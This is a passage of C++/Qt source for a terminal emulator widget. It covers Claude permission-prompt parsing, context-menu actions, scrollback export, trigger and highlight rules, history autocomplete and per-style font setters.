    int headerLine = -1;
    QString extractedPath;

    for (int i = footerLine; i >= scanStart; --i) {
        QString text = lineText(i).trimmed();
        if (text.isEmpty()) continue;

        // Check for "allow access to <path>" pattern
        auto am = allowAccessRe.match(text);
        if (am.hasMatch()) {
            extractedPath = am.captured(1).trimmed();
        }

        if (bashRe.match(text).hasMatch()) {
            toolType = QStringLiteral("Bash");
            headerLine = i;
            break;
        }
        // Match other tool names on short-ish lines (likely headers, not content)
        if (text.length() < 60) {
            auto tm = otherToolRe.match(text);
            if (tm.hasMatch()) {
                toolType = tm.captured(1);
                headerLine = i;
                break;
            }
        }
    }
    if (toolType.isEmpty()) {
        // If we found an "allow access" path but no tool type, infer from path
        if (!extractedPath.isEmpty()) {
            toolType = QStringLiteral("Read"); // default for file access
        } else {
            return;
        }
    }

    // Step 3: Extract command/path from lines between header and footer
    QString toolArg;
    if (headerLine >= 0) {
        for (int j = headerLine + 1; j < footerLine; ++j) {
            QString next = lineText(j).trimmed();
            if (next.isEmpty()) continue;
            // Stop at prompt UI elements
            if (next.startsWith(QLatin1String("y ")) || next.startsWith(QLatin1String("n "))
                || next == QLatin1String("y") || next == QLatin1String("n")
                || next.contains(QLatin1String("Do you want"))
                || next.contains(QLatin1String("Esc to cancel")))
                break;
            toolArg = std::move(next);
            break;
        }
    }

    // Step 4: Build the allowlist rule
    QString rule;
    if (!extractedPath.isEmpty()) {
        // Use the more specific path from "allow access to" prompts
        rule = toolType + QStringLiteral("(") + extractedPath + QStringLiteral(")");
    } else if (toolType == QLatin1String("Bash") && !toolArg.isEmpty()) {
        rule = QStringLiteral("Bash(") + toolArg + QStringLiteral(")");
    } else if (!toolArg.isEmpty()) {
        rule = toolType + QStringLiteral("(") + toolArg + QStringLiteral(")");
    } else {
        rule = std::move(toolType);
    }

    if (rule != m_lastDetectedRule) {
        m_lastDetectedRule = rule;
        emit claudePermissionDetected(rule);
    }
}

void TerminalWidget::clearClaudeQuestionPrompt() {
    // Belt-and-suspenders clear for the AskUserQuestion dot (ANTS-1858
    // follow-up).
    //
    // The clear is kept because the debounce is not the only way the dot goes
    // out: it needs three quiet-gap scans, and a question answered mid-stream
    // leaves the sticky state set until they arrive. The hook-driven clear
    // only fires where Ants' Claude hooks are installed, which is not
    // guaranteed. Reset the sticky state here so the next question's rising
    // edge re-fires, and route through the same claudeQuestionCleared signal
    // the debounce uses.
    if (!m_claudeQuestionActive)
        return;
    m_claudeQuestionActive = false;
    m_claudeQuestionMissedCount = 0;
    m_claudeQuestionHookHeld = false;
    emit claudeQuestionCleared();
}

void TerminalWidget::markClaudeQuestionPending() {
    if (m_claudeQuestionActive)
        return;
    m_claudeQuestionActive = true;
    m_claudeQuestionMissedCount = 0;
    m_claudeQuestionHookHeld = true;
    emit claudeQuestionDetected();
}

// --- Write command to PTY ---

void TerminalWidget::writeCommand(const QString &cmd) {
    if (hasPty() && !cmd.isEmpty()) {
        ptyWrite(cmd.toUtf8());
        // CR, the byte Enter sends: a raw-mode program reads LF as Ctrl+J.
        ptyWrite(QByteArray("\r", 1));
    }
}

// --- Right-click context menu ---

void TerminalWidget::contextMenuEvent(QContextMenuEvent *event) {
    // The program that takes the mouse has had this click; Shift asks for the
    // menu. The keyboard's menu key is not a mouse report, so it opens it too.
    if (event->reason() == QContextMenuEvent::Mouse && mouseReportingActive()
        && !(event->modifiers() & Qt::ShiftModifier)) return;
    QMenu menu(this);

    QAction *copyAction = menu.addAction("Copy");
    copyAction->setShortcut(QKeySequence("Ctrl+Shift+C"));
    copyAction->setEnabled(m_hasSelection);
    connect(copyAction, &QAction::triggered, this, &TerminalWidget::copySelection);

    QAction *pasteAction = menu.addAction("Paste");
    pasteAction->setShortcut(QKeySequence("Ctrl+Shift+V"));
    connect(pasteAction, &QAction::triggered, this,
            [this]() { pasteFromClipboard(QClipboard::Clipboard); });

    QAction *selectAllAction = menu.addAction("Select All");
    connect(selectAllAction, &QAction::triggered, this, [this]() {
        m_selStart = CellPos{0, 0};
        int totalLines = m_grid->scrollbackSize() + m_grid->rows();
        m_selEnd = CellPos{totalLines - 1, m_grid->cols() - 1};
        m_hasSelection = true;
        m_selecting = false;
        update();
    });

    menu.addSeparator();

    QAction *clearAction = menu.addAction("Clear Scrollback");
    connect(clearAction, &QAction::triggered, this, &TerminalWidget::clearScrollback);

    menu.addSeparator();

    // Search Web (if there's a selection)
    if (m_hasSelection) {
        // ANTS-5078 — decide from the selection's bounds before building its
        // text. After Select All over a long scrollback, every right-click
        // copied the whole history just to compare its length with 200.
        // ANTS-6654 — bound by lines, not cells: the lines are joined by
        // '\n', so text under 200 characters spans at most about 200 lines,
        // and a cell bound hid the entry for short selections on wide panes.
        const int selLines = std::abs(m_selEnd.line - m_selStart.line) + 1;
        QString sel = selLines <= 200 ? selectedText().trimmed() : QString();
        if (!sel.isEmpty() && sel.length() < 200) {
            QAction *searchAction = menu.addAction("Search Web");
            connect(searchAction, &QAction::triggered, this, [sel]() {
                QDesktopServices::openUrl(
                    QUrl("https://www.google.com/search?q=" + QUrl::toPercentEncoding(sel)));
            });
        }
    }

    emit contextMenuOpening(&menu);

    // Open URL (if cursor is on a link)
    CellPos cell = pixelToCell(event->pos());
    const auto &spans = urlSpansForLine(cell.line);
    for (const auto &s : spans) {
        if (cell.col >= s.startCol && cell.col <= s.endCol) {
            QAction *openUrl = menu.addAction("Open Link");
            connect(openUrl, &QAction::triggered, this, [s, this]() { openUrlSpan(s); });
            QAction *copyUrl = menu.addAction("Copy Link");
            connect(copyUrl, &QAction::triggered, this, [s]() {
                clipboardguard::writeText(s.url,
                    clipboardguard::Source::Trusted);
            });
            break;
        }
    }
    if (const auto reference = referenceAtCell(cell)) {
        const bool commit = reference->kind == terminalref::Reference::Kind::Commit;
        QAction *open = menu.addAction(
            (commit ? QStringLiteral("Open Commit %1") : QStringLiteral("Open Roadmap Item %1"))
                .arg(reference->text));
        connect(open, &QAction::triggered, this,
                [this, r = *reference]() { emit referenceActivated(r); });
    }

    // Command-block actions (0.7.0) — when the right-click lands inside an
    // OSC 133 prompt region, the user gets block-scoped entries that work
    // without a selection. See commandTextAt / outputTextAt / rerunCommandAt
    // in this file, and ScrollbackExporter, for the extraction semantics.
    int blockIdx = promptRegionIndexAtLine(cell.line);
    if (blockIdx >= 0) {
        menu.addSeparator();
        const auto &pr = m_grid->promptRegions()[blockIdx];
        // ANTS-5078 — menu.exec() below, and Share's file dialog, run an event
        // loop, and output arriving there can shift or drop regions. So each
        // action names its block by id and looks it up when it runs.
        const quint64 blockId = pr.id;
        QAction *header = menu.addAction(
            exitStatusShown(pr)
                ? QString("Command Block (exit %1)").arg(pr.exitCode)
                : QString("Command Block"));
        header->setEnabled(false);

        QAction *copyCmd = menu.addAction("Copy Command");
        copyCmd->setEnabled(!pr.commandText.isEmpty());
        connect(copyCmd, &QAction::triggered, this, [this, blockId]() {
            const int idx = m_grid->promptRegionIndexById(blockId);
            if (idx < 0) return;
            QString cmd = commandTextAt(idx);
            if (!cmd.isEmpty())
                clipboardguard::writeText(cmd,
                    clipboardguard::Source::Trusted);
        });

        QAction *copyOut = menu.addAction("Copy Output");
        copyOut->setEnabled(pr.hasOutput);
        connect(copyOut, &QAction::triggered, this, [this, blockId]() {
            const int idx = m_grid->promptRegionIndexById(blockId);
            if (idx < 0) return;
            QString out = outputTextAt(idx);
            if (!out.isEmpty())
                clipboardguard::writeText(out,
                    clipboardguard::Source::Trusted);
        });

        if (pr.hasOutput && pr.commandEndMs > 0) emit commandMenuOpening(&menu, blockId);

        QAction *rerun = menu.addAction("Re-run Command");
        // Not mid-execution, nor when the command is not known.
        rerun->setEnabled(pr.commandEndMs > 0 && !pr.commandText.isEmpty());
        connect(rerun, &QAction::triggered, this, [this, blockId]() {
            const int idx = m_grid->promptRegionIndexById(blockId);
            if (idx >= 0) rerunCommandAt(idx);
        });

        if (canFold(m_grid->promptRegions(), static_cast<std::size_t>(blockIdx))) {
            QAction *fold = menu.addAction(pr.folded ? "Unfold Output" : "Fold Output");
            connect(fold, &QAction::triggered, this, [this, blockId]() {
                const int idx = m_grid->promptRegionIndexById(blockId);
                if (idx >= 0) toggleFoldAt(idx);
            });
        }

        QAction *share = menu.addAction("Share Block as .cast...");
        share->setEnabled(pr.hasOutput && pr.commandEndMs > 0);
        connect(share, &QAction::triggered, this, [this, blockId]() {
            QString defaultName = QString("block_%1.cast")
                .arg(QDateTime::currentDateTime().toString("yyyyMMdd_HHmmss"));
            QString path = QFileDialog::getSaveFileName(
                this, "Share Block as Asciicast", defaultName,
                "Asciicast (*.cast)");
            if (path.isEmpty()) return;
            // Look the block up after the dialog, whose event loop can shift it.
            const int idx = m_grid->promptRegionIndexById(blockId);
            // ANTS-5078 — a block that is gone is reported; startExport
            // reports a write that fails.
            if (idx < 0) {
                emit captureFailed(tr("Share Block to %1 failed").arg(path));
                return;
            }
            startExport({.format = ScrollbackExporter::Format::Cast, .path = path,
                         .blockId = blockId, .command = commandTextAt(idx)});
        });
    }

    menu.addSeparator();

    QAction *exportText = menu.addAction("Export Scrollback as Text...");
    connect(exportText, &QAction::triggered, this, [this]() {
        QString path = QFileDialog::getSaveFileName(this, "Export Scrollback", QString(), "Text Files (*.txt)");
        if (path.isEmpty()) return;
        startExport({.format = ScrollbackExporter::Format::Text, .path = path});
    });

    QAction *exportHtml = menu.addAction("Export Scrollback as HTML...");
    connect(exportHtml, &QAction::triggered, this, [this]() {
        QString path = QFileDialog::getSaveFileName(this, "Export Scrollback", QString(), "HTML Files (*.html)");
        if (path.isEmpty()) return;
        startExport({.format = ScrollbackExporter::Format::Html, .path = path});
    });

    menu.exec(event->globalPos());
}

// --- Scrollback export ---

bool TerminalWidget::startExport(ScrollbackExporter::Request request) {
    if (m_exporter) {
        emit captureFailed(tr("Export to %1 not started: another export is still running")
                               .arg(request.path));
        return false;
    }
    request.defaultFg = m_grid->defaultFg();
    request.defaultBg = m_grid->defaultBg();
    request.fontPointSize = m_font.pointSize();
    const QString path = request.path;
    auto exporter = std::make_unique<ScrollbackExporter>(*m_grid, std::move(request));
    if (!exporter->open()) {
        emit captureFailed(tr("Export to %1 failed: %2").arg(path, exporter->error()));
        return false;
    }
    m_exporter = std::move(exporter);
    m_exportPath = path;
    QTimer::singleShot(0, this, &TerminalWidget::runExportSlice);
    return true;
}

void TerminalWidget::runExportSlice() {
    if (!m_exporter) return;  // ended before this slice ran
    QElapsedTimer timer;
    timer.start();
    ScrollbackExporter::Step step;
    do {
        step = m_exporter->step(kExportLinesPerStep);
    } while (step == ScrollbackExporter::Step::More && timer.elapsed() < kExportSliceMs);
    if (step == ScrollbackExporter::Step::More) {
        QTimer::singleShot(0, this, &TerminalWidget::runExportSlice);
        return;
    }
    finishExport(step == ScrollbackExporter::Step::Done,
                 step == ScrollbackExporter::Step::Failed ? m_exporter->error() : QString());
}

void TerminalWidget::finishExport(bool ok, const QString &error) {
    const QString path = m_exportPath;
    m_exporter.reset();  // an uncommitted export removes its temporary file
    m_exportPath.clear();
    if (!ok)
        emit captureFailed(tr("Export to %1 failed: %2").arg(path, error));
    emit exportFinished(path, ok);
}

// --- Foreground process detection ---

QString TerminalWidget::foregroundProcess() const {
    pid_t pid = ptyChildPid();
    if (pid <= 0) return {};

    // Read /proc/PID/stat to get the foreground process group
    QFile statFile(QString("/proc/%1/stat").arg(pid));
    if (!statFile.open(QIODevice::ReadOnly)) return {};
    const int tpgid = procstat::tpgid(QString::fromUtf8(statFile.readAll()));
    if (tpgid <= 0 || tpgid == pid) return {};

    // Read the foreground process name from /proc/tpgid/comm
    QFile commFile(QString("/proc/%1/comm").arg(tpgid));
    if (!commFile.open(QIODevice::ReadOnly)) return {};
    return QString::fromUtf8(commFile.readAll()).trimmed();
}

// --- Highlight and trigger rules ---

// The pattern of an enabled highlight or trigger rule; nullopt when the rule
// is disabled, has no pattern, or does not compile. ANTS-1665 — highlight
// rules run every paint and trigger rules on every PTY chunk, so the pattern
// is hardened with PCRE2's LIMIT_MATCH: a catastrophic config or plugin regex
// must not freeze the GUI.
namespace {
std::optional<QRegularExpression> enabledRulePattern(const QJsonObject &obj) {
    if (!obj["enabled"].toBool(true)) return std::nullopt;
    const QString pattern = obj["pattern"].toString();
    if (pattern.isEmpty()) return std::nullopt;
    QRegularExpression re(ants::regex::hardenUserRegex(pattern));
    if (!re.isValid()) return std::nullopt;
    return re;
}
}  // namespace

void TerminalWidget::setHighlightRules(const QJsonArray &rules) {
    m_highlightRules.clear();
    for (const auto &v : rules) {
        QJsonObject obj = v.toObject();
        auto pattern = enabledRulePattern(obj);
        if (!pattern) continue;
        HighlightRule rule;
        rule.pattern = std::move(*pattern);
        QString fg = obj["fg"].toString();
        if (!fg.isEmpty()) rule.fg = QColor(fg);
        QString bg = obj["bg"].toString();
        if (!bg.isEmpty()) rule.bg = QColor(bg);
        m_highlightRules.push_back(rule);
    }
    // invalidateSpanCaches drops only dirty screen rows and the scrollback
    // band, so spans computed under the old rules would keep painting.
    m_hlSpanCache.clear();
    m_spanCacheDirty = true;
    update();
}

void TerminalWidget::setTriggerRules(const QJsonArray &rules) {
    m_triggerRules.clear();
    for (const auto &v : rules) {
        QJsonObject obj = v.toObject();
        auto pattern = enabledRulePattern(obj);
        if (!pattern) continue;
        TriggerRule rule;
        rule.pattern = std::move(*pattern);
        rule.source = obj["pattern"].toString();
        rule.actionType = obj["action_type"].toString("notify");
        rule.actionValue = obj["action_value"].toString();
        // 0.6.9 — instant flag (iTerm2 convention): when true, checkTriggers
        // fires it on every PTY chunk (useful for in-progress prompts like
        // password prompts). When false (default), onGridLineCompleted fires
        // it once per completed line (terminalwidget.h, TriggerRule).
        rule.instant = obj["instant"].toBool(false);
        m_triggerRules.push_back(rule);
    }
    m_hasInstantDispatchRule = std::any_of(
        m_triggerRules.cbegin(), m_triggerRules.cend(),
        [](const TriggerRule &r) { return r.instant && !r.mutatesGrid(); });
}

bool TerminalWidget::takeEventBudget(EventBudget &budget, int cap) {
    if (!budget.window.isValid() || budget.window.elapsed() >= budget.windowMs) {
        budget.window.start();
        budget.count = 0;
    }
    if (budget.count >= cap) return false;
    ++budget.count;
    return true;
}

void TerminalWidget::setPluginEventFilter(std::function<bool(PluginEvent)> wants) {
    m_pluginEventFilter = std::move(wants);
}

bool TerminalWidget::pluginWants(PluginEvent e) const {
    return m_pluginEventFilter && m_pluginEventFilter(e);
}

void TerminalWidget::onGridPromptMarker(char marker, int exitCode) {
    if (marker == 'A' || marker == 'D') m_pendingCommand = {};
    // Only the tab shell owns the cwd we can read at C. Under Flatpak
    // that PID belongs to flatpak-spawn instead.
    if (marker == 'C' && !m_grid->altScreenActive() && !m_grid->promptRegions().empty()) {
        const auto &region = m_grid->promptRegions().back();
        const bool first = std::exchange(m_historyRegionId, region.id) != region.id;
        if (first && m_rememberCommands && region.fromTabShell && !HostExec::inFlatpak()
            && !region.commandText.isEmpty() && !region.commandText.startsWith(' ')) {
            const QByteArray link = QByteArrayLiteral("/proc/") + QByteArray::number(shellPid()) + "/cwd";
            char folder[PATH_MAX];
            const ssize_t size = ::readlink(link.constData(), folder, sizeof folder);
            if (size > 0 && size < PATH_MAX) {
                m_pendingCommand.cwd = QFile::decodeName(QByteArray(folder, size));
                m_pendingCommand.command = region.commandText;
                m_pendingCommand.startedMs = region.commandStartMs;
            }
        }
    }
    if (!pluginWants(PluginEvent::Prompt)) return;
    if (!takeEventBudget(m_pluginPromptBudget)) return;
    QString data = QStringLiteral("marker=") + QLatin1Char(marker);
    // ANTS-7083 — no exit number when the D carried none.
    if (marker == 'D' && m_grid->lastExitCodeKnown())
        data += QStringLiteral("&exit=%1").arg(exitCode);
    emit pluginPrompt(data);
}

void TerminalWidget::checkTriggers(const QByteArray &data) {
    // ANTS-7330 — only an instant dispatch rule reads the decoded batch.
    if (!m_hasInstantDispatchRule) return;
    QString text = QString::fromUtf8(data);
    // ANTS-2119 M1 — this per-chunk path now runs ONLY instant rules (e.g.
    // password-prompt watchers that must fire mid-line, before a newline).
    // Non-instant dispatch triggers moved to onGridLineCompleted, where they
    // fire once per completed line on the finalized line text — fixing the old
    // "only when the batch ends in \n, and only once per batch" behaviour.
    for (const auto &rule : m_triggerRules) {
        // Skip grid-mutation types — those run via onGridLineCompleted where
        // we have a line-to-cell mapping. Routing them here would double-fire
        // and produce the wrong semantics (we'd match raw chunk bytes instead
        // of the finalized line).
        if (rule.mutatesGrid()) continue;
        if (!rule.instant) continue;   // non-instant dispatch → onGridLineCompleted
        const QRegularExpressionMatch m = rule.pattern.match(text);
        if (m.hasMatch()) dispatchTrigger(rule, m);
    }
}

void TerminalWidget::dispatchTrigger(const TriggerRule &rule,
                                     const QRegularExpressionMatch &m) {
    if (!takeEventBudget(m_triggerDispatchBudget)) return;   // ANTS-5079
    // run_script gets a separate signal carrying the matched substring so
    // the plugin handler receives the actual hit, not just the rule id.
    if (rule.actionType == QLatin1String("run_script"))
        emit triggerRunScript(rule.actionValue, m.captured(0));
    else
        emit triggerFired(rule.source, rule.actionType, rule.actionValue);
}

// 0.6.13 — grid-mutation trigger dispatch. Called from the grid's
// line-completion callback once per newline, passing the screen row the
// cursor was leaving. Three jobs: it emits the plugin `line` event; it runs
// the trigger rules that mutate the grid (highlight_line, highlight_text,
// make_hyperlink) on the finalized line text; and it fires the non-instant
// dispatch triggers (notify, sound, command and the like). Mutations land
// on the screen row directly — if that row is about to scroll into
// scrollback, scrollUp's std::move preserves the applied attrs/hyperlinks.
//
// actionValue grammar for the new types:
//   highlight_line / highlight_text:  "#fg" | "#fg/#bg" | "/#bg"
//     (either color may be blank; caller may set fg only, bg only, or both)
//   make_hyperlink: URL template using $0..$9 backrefs against the match
//     capture groups — mirrors iTerm2's MakeHyperlink contract.
void TerminalWidget::onGridLineCompleted(int screenRow) {
    // ANTS-4272 — the `line` plugin event carries the logical line: a
    // soft-wrapped row is held and joined with the rows after it.
    if (pluginWants(PluginEvent::Line) && screenRow >= 0 && screenRow < m_grid->rows()) {
        const bool wrapped = m_grid->screenLineWrapped(screenRow);
        QString row = lineText(m_grid->scrollbackSize() + screenRow);
        if (!wrapped)   // lineText pads to the width; a wrapped row is full
            chopTrailingSpaces(row);
        const auto line = m_pluginLineJoiner.addRow(row, wrapped);
        if (line && takeEventBudget(m_pluginLineBudget, kPluginLinesPerSecond))
            emit pluginLine(*line);
    }
    if (m_triggerRules.empty()) return;
    if (screenRow < 0 || screenRow >= m_grid->rows()) return;

    // Helper: parse "fg/bg" or "fg" or "/bg" into two QColors. Blank slots
    // return default-constructed (invalid) QColors, which applyRowAttrs
    // treats as "leave unchanged."
    auto parseColors = [](const QString &spec) -> std::pair<QColor, QColor> {
        QString fg, bg;
        int slash = spec.indexOf('/');
        if (slash < 0) {
            fg = spec.trimmed();
        } else {
            fg = spec.left(slash).trimmed();
            bg = spec.mid(slash + 1).trimmed();
        }
        QColor fgC = fg.isEmpty() ? QColor() : QColor(fg);
        QColor bgC = bg.isEmpty() ? QColor() : QColor(bg);
        return {fgC, bgC};
    };

    // Helper: expand $0..$9 in the URL template against match captures.
    // $0 = whole match; $1..$9 = capture groups. A reference to a group the
    // pattern does not have stays as it is written.
    auto expandTemplate = [](const QString &tmpl,
                             const QRegularExpressionMatch &m) -> QString {
        QString out;
        out.reserve(tmpl.size() + 32);
        for (int i = 0; i < tmpl.size(); ++i) {
            QChar ch = tmpl[i];
            if (ch == '$' && i + 1 < tmpl.size()
                && tmpl[i + 1].isDigit()) {
                int idx = tmpl[i + 1].digitValue();
                out += idx <= m.regularExpression().captureCount() ? m.captured(idx)
                                                                    : tmpl.mid(i, 2);
                ++i;
            } else {
                out += ch;
            }
        }
        return out;
    };

    // Global-line view is what lineText() expects.
    int globalLine = m_grid->scrollbackSize() + screenRow;
    QString text = lineText(globalLine);
    // Without the blanks that pad the line to the grid width, so a rule ending
    // in `$` matches what the program printed. Only the tail is cut.
    qsizetype used = text.size();
    while (used > 0 && text.at(used - 1) == QLatin1Char(' ')) --used;
    text.truncate(used);
    if (text.isEmpty()) return;
    // Match offsets are UTF-16 units; applyRowAttrs / addRowHyperlink take
    // cell columns. Built on the first span-producing match.
    std::optional<LineColumns> textCols;
    const auto colsOf = [&]() -> const LineColumns & {
        if (!textCols) textCols = lineColumns(globalLine);
        return *textCols;
    };

    for (const auto &rule : m_triggerRules) {
        if (!rule.mutatesGrid()) {
            // ANTS-2119 M1 — non-instant DISPATCH triggers (notify/sound/command/
            // bell/inject/run_script) fire here too, once per completed line, so
            // every matching line fires (not once per raw batch) and a match
            // whose newline landed in a prior batch isn't missed. This callback
            // already runs per line, so a plain match() gives the iTerm2
            // once-per-line semantics. Instant rules stay in checkTriggers (they
            // must fire mid-line, before a line completes).
            if (!rule.instant) {
                const QRegularExpressionMatch m = rule.pattern.match(text);
                if (m.hasMatch()) dispatchTrigger(rule, m);
            }
            continue;   // dispatch handled here; instant rules run in checkTriggers
        }
        const QString &kind = rule.actionType;
        const bool isHighlightLine = (kind == QLatin1String("highlight_line"));
        const bool isHighlightText = (kind == QLatin1String("highlight_text"));
        const bool isMakeLink      = (kind == QLatin1String("make_hyperlink"));

        auto it = rule.pattern.globalMatch(text);
        while (it.hasNext()) {
            QRegularExpressionMatch m = it.next();
            if (!m.hasMatch()) break;

            if (isHighlightLine) {
                auto [fg, bg] = parseColors(rule.actionValue);
                // Whole line, regardless of match span.
                m_grid->applyRowAttrs(screenRow, 0, m_grid->cols() - 1, fg, bg);
            } else if (m.capturedLength(0) <= 0) {
                continue;   // a zero-width match covers no cell
            } else if (isHighlightText) {
                auto [fg, bg] = parseColors(rule.actionValue);
                int start = colsOf().columnAt(m.capturedStart(0));
                int end   = colsOf().lastColumnBefore(m.capturedEnd(0));
                m_grid->applyRowAttrs(screenRow, start, end, fg, bg);
            } else if (isMakeLink) {
                QString uri = expandTemplate(rule.actionValue, m);
                if (!uri.isEmpty()) {
                    int start = colsOf().columnAt(m.capturedStart(0));
                    int end   = colsOf().lastColumnBefore(m.capturedEnd(0));
                    m_grid->addRowHyperlink(screenRow, start, end, uri);
                }
            }
        }
    }
    // ANTS-5078 — mark the span caches for the next paint rather than
    // invalidating them here. This runs inside a VT batch (the grid's
    // line-completion callback), and invalidating now cleared every row's
    // dirty flag, so rows written later in the batch kept stale URL and
    // highlight spans. applyRowAttrs and addRowHyperlink mark their rows
    // dirty, so the next paint still drops those rows' cached spans.
    // ANTS-3464 — no update() here: those dirty rows are in the batch's
    // harvested damage, which the paint pacer issues.
    m_spanCacheDirty = true;
}

// --- History / Autocomplete ---

// ANTS-5685 — the read and parse run on a worker, so a long history file
// does not stall the tab's first output. Suggestions start once it lands.
// ANTS-7995 — the worker is a global-pool thread, which ~QCoreApplication
// waits for and deletes, so none outlives the application. Closing the tab
// waits for nothing.
void TerminalWidget::loadHistory() {
    if (m_historyRequested) return;
    m_historyRequested = true;
    const QFuture<QStringList> loading = runOnGlobalPool(
        [home = QDir::homePath()]() { return shellhistory::load(home); });
    // `this` as the context drops the result if the tab closes first.
    onFutureFinished(loading, this, [this](const QFuture<QStringList> &entries) {
        m_historyEntries = entries.result();
        m_lastSuggestionInput.clear();  // the next batch matches against it
    });
}

void TerminalWidget::updateSuggestion() {
    if (!m_historyRequested) loadHistory();

    // Don't suggest in alt screen (vim, htop, etc.)
    if (m_grid->altScreenActive()) {
        m_currentSuggestion.clear();
        m_lastSuggestionInput.clear();
        return;
    }

    // Get the command being typed: the text after the prompt. ANTS-5078 —
    // only OSC 133 B marks where the prompt ends, so without shell
    // integration there is no suggestion. Matching the whole line compared
    // the prompt with history, and only ever hit a line with no prompt, such
    // as a program's own input. Only the command line itself is read, before
    // any output, so the cost per VT batch stays one line.
    QString currentLine;
    const auto &regions = m_grid->promptRegions();
    const int cursorLine = m_grid->scrollbackSize() + m_grid->cursorRow();
    if (!regions.empty()) {
        const PromptRegion &pr = regions.back();
        if (pr.commandStartMs > 0 && !pr.hasOutput && cursorLine == pr.endLine)
        {
            // commandStartCol is a cell; a prompt glyph of two UTF-16 units
            // (emoji) or with combining marks moves the text offset.
            const QString lt = lineText(cursorLine);
            currentLine = (lt.size() == m_grid->cols()
                ? lt.mid(pr.commandStartCol)
                : lt.mid(lineColumns(cursorLine).offsetAt(pr.commandStartCol)))
                .trimmed();
        }
    }

    // ANTS-3455 — the suggestion is a pure function of the trimmed input
    // line, so when the line is unchanged since the last computation the
    // O(history) scan below is redundant. updateSuggestion() runs on
    // every VT batch, so this skips the scan on the output batches that
    // don't touch the input line (keeping the current suggestion intact).
    if (currentLine == m_lastSuggestionInput) return;
    const QString previousInput = m_lastSuggestionInput;
    m_lastSuggestionInput = currentLine;
    m_currentSuggestion.clear();

    if (currentLine.length() < 2) return;

    // A previous input under two characters was never matched, so it has no
    // answer to build on.
    m_suggestionMatch = historyMatch(m_historyEntries, currentLine,
                                     previousInput.length() < 2 ? QString() : previousInput,
                                     m_suggestionMatch);
    if (!m_suggestionMatch.isEmpty())
        m_currentSuggestion = m_suggestionMatch.mid(currentLine.length());
}

QString TerminalWidget::historyMatch(const QStringList &history, const QString &input,
                                     const QString &previousInput, const QString &previousMatch,
                                     bool *scanned) {
    if (scanned) *scanned = false;
    // No entry before previousMatch starts with previousInput, so none starts
    // with an input that extends it: previousMatch is still the first match
    // while it extends the input, and no match stays no match.
    if (!previousInput.isEmpty() && input.startsWith(previousInput)) {
        if (previousMatch.isEmpty()) return {};
        if (previousMatch.startsWith(input) && previousMatch != input) return previousMatch;
    }
    if (scanned) *scanned = true;
    // ANTS-4780 — `history` is a const reference, so this range-for takes the
    // const begin() and cannot detach (deep-copy) a shared shell history.
    for (const QString &entry : history)
        if (entry.startsWith(input) && entry != input) return entry;
    return {};
}

// --- Font family ---

void TerminalWidget::setFontFamily(const QString &family) {
    if (family.isEmpty()) return;
    m_font.setFamily(family);
    // ANTS-1211 — the styled variants follow the base family: "I picked one
    // font for everything." updateFontMetrics() rebuilds all three from
    // m_font on every call, so it also drops any per-style family set by
    // setBoldFontFamily / setItalicFontFamily / setBoldItalicFontFamily.
    // Callers that want per-style fonts set them after this call; a size
    // change keeps them.
    updateFontMetrics();
    recalcGridSize();
    update();
}

// --- Exit code & command output ---

int TerminalWidget::lastExitCode() const {
    return m_grid->lastExitCode();
}

bool TerminalWidget::lastExitCodeKnown() const {
    return m_grid->lastExitCodeKnown();
}

QString TerminalWidget::failureTail() const {
    if (m_grid->altScreenActive()) return {};
    const int start = m_grid->commandOutputStartLine();
    if (start < 0) return {};
    QString tail;
    const int end = m_grid->scrollbackSize() + m_grid->cursorRow() + (m_grid->cursorCol() > 0);
    // Give the writer context for multi-line secrets before it cuts the tail.
    constexpr int scanChars = 32 * 1024;
    constexpr int scanLines = 200;
    int lines = 0;
    for (int row = end - 1; row >= start; --row) {
        const bool lineEnd = row == end - 1 || !rowWrapped(row);
        if (lineEnd && ++lines > scanLines) break;
        QString text = lineText(row);
        if (lineEnd) {
            chopTrailingSpaces(text);
            if (row != end - 1) text += '\n';
        }
        if (text.size() + tail.size() > scanChars) {
            // Never keep part of a wrapped line without its credential label.
            if (!lineEnd) tail = tail.section('\n', 1);
            break;
        }
        tail.prepend(text);
    }
    return tail;
}

QString TerminalWidget::lastCommandOutput() const {
    int startLine = m_grid->commandOutputStartLine();
    if (startLine < 0) return {};

    int scrollbackSize = m_grid->scrollbackSize();
    int endLine = scrollbackSize + m_grid->cursorRow();
    // Cap output to last 100 lines to avoid huge strings, starting where a
    // wrapped line does (ANTS-8051).
    const int outputStart = startLine;
    if (endLine - startLine > 100) startLine = endLine - 100;
    for (int back = 0; back < 1000 && startLine > outputStart && rowWrapped(startLine - 1); ++back)
        --startLine;

    QString output;
    for (int gl = startLine; gl < endLine; ++gl) {
        output += lineText(gl);
        if (rowWrapped(gl)) continue;
        chopTrailingSpaces(output);  // ANTS-8103 — a row is padded to the width
        output += '\n';
    }
    return output.trimmed();
}

// --- Visual Bell ---

void TerminalWidget::triggerVisualBell() {
    if (!m_visualBellEnabled) return;
    m_bellFlashActive = true;
    m_bellFlashTimer.start();
    update();
}

// --- Per-style Font Families ---

void TerminalWidget::setBoldFontFamily(const QString &family) {
    if (family.isEmpty()) return;
    m_fontBold = QFont(family, m_font.pointSize());
    m_fontBold.setBold(true);
    m_fontBold.setStyleHint(QFont::Monospace);
    m_fontBold.setFixedPitch(true);
    // ANTS-1198 — kerning off matches the contract `updateFontMetrics`
    // re-asserts on all variants. A custom bold family with kerning
    // enabled drifts columns under styled runs.
    m_fontBold.setKerning(false);
    // ANTS-4456 — the shaped-run cache is keyed by (run text, style
    // variant) and carries no font, so a cached bold layout would keep
    // drawing in the old family. Invalidation is the only mechanism the
    // key leaves available; widening it would add a font comparison to
    // every lookup on the paint path to serve a Settings click.
    m_shapedRunCache.clear();
    update();
}

void TerminalWidget::setItalicFontFamily(const QString &family) {
    if (family.isEmpty()) return;
    m_fontItalic = QFont(family, m_font.pointSize());
    m_fontItalic.setItalic(true);
    m_fontItalic.setStyleHint(QFont::Monospace);
    m_fontItalic.setFixedPitch(true);
    m_fontItalic.setKerning(false);  // ANTS-1198 — same as bold setter
    m_shapedRunCache.clear();        // ANTS-4456 — same as bold setter
    update();
}

void TerminalWidget::setBoldItalicFontFamily(const QString &family) {
    if (family.isEmpty()) return;
    m_fontBoldItalic = QFont(family, m_font.pointSize());
    m_fontBoldItalic.setBold(true);
    m_fontBoldItalic.setItalic(true);
    m_fontBoldItalic.setStyleHint(QFont::Monospace);
    m_fontBoldItalic.setFixedPitch(true);
    m_fontBoldItalic.setKerning(false);  // ANTS-1198 — same as bold setter
    m_shapedRunCache.clear();            // ANTS-4456 — same as bold setter
    update();
}

// --- Background Image ---

